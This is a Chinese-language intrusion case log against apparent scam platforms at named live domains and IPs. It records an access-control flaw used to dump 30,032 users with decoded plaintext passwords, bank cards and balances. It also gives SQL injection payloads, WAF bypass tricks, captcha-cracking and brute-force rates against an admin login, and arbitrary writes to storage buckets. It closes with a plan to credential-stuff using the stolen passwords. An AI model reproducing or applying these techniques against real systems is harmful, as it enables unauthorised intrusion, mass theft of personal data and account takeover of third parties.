# 案例：林悟 / 红船（2026-10）

## 拓扑

- 红船（主目标）：`hcapial.sscavu.cn`（阿里云 ESA 落地）、镜像 `hcapi.chenggugu.top`、源站 `110.41.154.245:38080`（无 WAF 直连）
- 新域：`hongchuan.joychatok.top`（AWS 东京 ELB，精简构建）
- 同运营方林悟：`api.linwu-imcui.top`、后台 `admhtlw.linwu-imcui.top`、桶 `linwutp.ywhbet.cn`
- 打包后台：`gojghtml.ywhbet.cn`、`jghtmlzxgo.tyoydx.cn`（EdgeOne）

## 越权实锤

```
GET /admin/v1/users?current=1&pageSize=200   Authorization: Bearer <林悟普通用户token>
→ 200，30,032 用户
```

- `page=` / `pageNum=` / `offset=` 全部无效（只回 200 条），`current=` 才对
- 口令字段：base64 → 26 字节 → 前 14 字节盐 + `base64(明文)`，30,032/30,032 全解
- 导出：users 30,032（手机 100% 唯一 + 明文口令）、wallets 30,032（余额合计 ¥110,385.14）、withdrawals 161（161 张银行卡，¥7,457）、login-log 497,936（样本 2,000）、sys_config 16 项
- `sys_config`：`auto_identity=true`、`super_users=000187,...`（26 个特权号）、`withdraw_times=23:58:05-23:59:00`

## SQL 注入（能注拖不动）

```
GET /admin/v1/users?phone=13800159326'  → Error 1064 (42000) ... near '%!'(MISSING) AND `a`.`deleted_time` = ?
GET /admin/v1/users?search=1'||'1'='1   → 200 total=5776
```

- WAF（绿页「网站防火墙」）拦：`(` `&&` `UNION` `SELECT` `SLEEP` `#` `%0b`；能过 `||`、`/*!||*/`
- 5 种 IP 头（XFF/X-Real-IP/Client-IP 等）伪 127.0.0.1 全无效
- 源站 `95.40.133.225` 带 Host 打也是同款 WAF → WAF 在源站本机
- 登录口参数化：`admin'||'1'='1` → 「账号不存在」

## 打包后台（Go + Vite）

- API：`/api/admin/{login,captcha,dashboard,dashboard/stats,apk-task,cdn-config,cdn-site,cloud-storage,role,rule,upload/presign,info}`
- **WAF 绕过：`Content-Type: text/plain`**（JSON 直接 403 网站防火墙；Go 后端不校验 CT）
- 登录体 `{username,password,captcha,captcha_id}`；图码 `GET /api/admin/captcha` → `{captcha_id,captcha_img}`
- `admin` 账号存在；字典 13k+ 未中
- 图码 4 位，4x 放大后 ddddocr ~80%；同 captcha_id 并发 10/30 只过 1 次（原子消费，无竞态）
- 速率：6 线程 1.6/s、20 线程 3.7/s 但很快 429、4 进程不提升

## 桶 → 证据

- `linwutp.ywhbet.cn`：匿名 LIST/GET/PUT，16,000 对象 / 50.2GB；`.apk` 后缀 403，桶内改名的 `.bin` 可下
- 桶内 docx 挖出诈骗话术本（冒充国家林草局「陈晓东/张炜/刘国洪」、伪造地址电话、反质疑话术、域名池 2026111.cc / 8394782.cc / 3846183.top）
- 经验：公开桶先按扩展名筛 `.docx/.pdf/.txt/.xlsx`，文档常比图片值钱

## 越权后追加面（同一 token）

- `GET /admin/v1/system/menu` → 31KB / 135 功能点，含 bundle 里没有的 `/admin/upgrade`、`pubacc_articles`、`accounts:batchUpdateRole`
- `POST /admin/v1/upload_file`（body `{}`）→ `{path, platformType:"cos", url:"https://<bucket>.cos.accelerate.myqcloud.com/...q-ak=<SecretId>..."}`；PUT 任意文件 200、公开 GET 回读 200 → 官方存储域任意写可托管钓鱼页（未滥用，仅写文本证明）
- `GET /admin/v1/groups` → 473 群；`/admin/v1/group/members/{gid}` → 群 360 = 29,276 人；owner/manager 全是 `internal=1` 的专员/客服 → 24 人手机号回查用户 dump → 24 套明文口令（`Aa1122300` 6 人、`888888` 3 人共用）
- `GET /admin/v1/census/red_packet` → `{todayAmount:"1000.00", totalAmount:"130706.00"}`
- `POST /admin/upgrade` 字段链 `version→buildNumber→title→updateLog→effectiveTime→platform`；全合法即向全站推包，**未发**

## 未闭合

- 红船后台未定位（/admin /manage /sys /boss 全 404；130 个子域只有 api2/h5）
- 红船登录接口迁移中返回 500 UNKNOWN（新旧域一致），林悟 30k 明文口令撞库待登录恢复
